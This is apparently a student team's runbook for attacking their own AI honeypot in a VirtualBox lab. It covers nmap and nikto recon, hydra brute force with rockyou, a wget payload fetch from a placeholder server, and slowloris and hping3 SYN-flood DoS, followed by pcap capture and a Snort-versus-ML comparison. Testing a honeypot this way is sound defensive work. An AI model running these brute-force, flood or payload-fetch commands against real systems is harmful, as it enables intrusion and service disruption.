# Mohamed Maged — Attack & Wild-Data Engineer

**Owns:** VM lab network, all real-tool attacks, pcaps, Snort comparison, VPS wild arm.
**Demo part:** the attack story — real tools vs. honeypot + signature-vs-ML comparison.

Tasks: M1–M8 (see `AI_Honeypot_Workload_Plan.docx`).

---

## 0. Prerequisites

- Phase 0 done: Adham's services verified (`python run_demo.py status` works)
- VirtualBox VMs from Lab 0: **Kali** and the machine running the honeypot, on internal network `lab`
- If no lab net: honeypot can run on the dev host at `127.0.0.1` ports 2222/2121/8080

## 1. Recon attacks (M2)

From Kali, target the honeypot IP (e.g. `192.168.x.20`):

```bash
nmap -sV -p 2222,2121,8080 <HONEYPOT_IP>
nmap -sS -p- <HONEYPOT_IP>            # fast SYN scan
gobuster dir -u http://<HONEYPOT_IP>:8080 -w /usr/share/wordlists/dirb/common.txt
nikto -h http://<HONEYPOT_IP>:8080
```

**Verify:** sessions appear in `data/logs/sessions.jsonl` with `recon`/`web_recon` behavior; GUI feed shows verdicts.

## 2. Brute force (M3)

```bash
# SSH — note our honeypot accepts on the 3rd try, so hydra will get in; that's fine
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -s 2222 ssh://<HONEYPOT_IP>

# FTP
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -s 2121 ftp://<HONEYPOT_IP>
```

HTTP brute: use Burp Intruder against `http://<HONEYPOT_IP>:8080/login`, or the GUI button.

**Verify:** `brute_force_ssh` / `brute_force_ftp` / `brute_force_http` verdicts in the feed.

## 3. Malware delivery + DoS (M4, M5)

```bash
# M4 — inside an SSH session or via HTTP upload, fetch a payload:
wget http://<YOUR_HTTP_SERVER>/shell.sh    # anything — it gets quarantined

# M5 — DoS (short controlled bursts only!)
python3 attacks/slowloris.py <HONEYPOT_IP> 8080 &
hping3 -S -p 8080 --flood --rand-source <HONEYPOT_IP>   # 30–60s max, then stop
```

**Verify:** `malware_delivery` verdict + file in `data/quarantine/`; `dos_attempt` verdict + block rule in `data/blocklist.txt`.

## 4. VPS wild arm (M7) — OPTIONAL, only if someone wants real internet data

**Skip this unless the team opts in — the project is complete without it.** Costs a few euros for ~48h. If attempted, follow `ai_honeypot/deploy/VPS_WILD.md` exactly:

1. Rent cheapest Ubuntu VPS → open only ports 2222/2121/8080 (+SSH admin port)
2. Copy `ai_honeypot/` up, `pip install -r requirements.txt`
3. Run: `python run_demo.py services` (low-interaction only — do NOT enable LLM/advanced response on a public IP without reading the safety checklist)
4. Leave it ~48h. Real scanners/brute-forcers will find it.
5. Pull `data/logs/sessions.jsonl` + `data/quarantine/` back, then **destroy the VPS**

**Verify:** real-world IPs (not 127.0.0.1) in the wild sessions file.

## 5. PCAPs + Snort (M8) — do during the Kali runs

```bash
# On Kali, capture while attacking:
sudo tcpdump -i eth0 -w ~/honeypot_attacks.pcap host <HONEYPOT_IP> and tcp port 2222 or tcp port 2121 or tcp port 8080

# Or on the honeypot host:
sudo tshark -i any -w ~/honeypot_attacks.pcap host <KALI_IP>
```

Then run our signature rules:

```bash
sudo snort -r ~/honeypot_attacks.pcap -c snort/rules.rules -A console
# count alerts per SID → these map to our attack classes
```

**Deliverable for report:** table of Snort alerts per class vs. our ML verdicts on the same sessions — that's the signature-vs-ML comparison. Copy `snort/alerts*.log` into the repo.

## 6. Human + benign traffic (M6)

- Manual SSH login with realistic typing speed (slow passwords — the server waits 180s now)
- A few normal-looking logins: `ssh -p 2222 admin@<IP>`, run `ls`, `exit`
- These become the `human_intruder`/`benign` contrast classes

## 7. How to demo your part (90 sec)

1. *"We didn't simulate — we attacked it with real tools."* Show a Kali terminal (or screen recording) running hydra/nmap.
2. Show the resulting session in the GUI feed with its ML verdict.
3. Show the Snort alert count vs. ML verdict table: *"signatures catch known patterns; our classifier also catches low-and-slow and novel variants — here's where they disagree."*
4. VPS (only if deployed): *"the same honeypot also sat on the public internet — X sessions from real attackers."* Otherwise skip this point.

**If the lab VMs aren't available:** the GUI's six attack buttons produce the same session types — say so honestly and show the Snort rules still apply to pcaps from `data/pcaps/`.
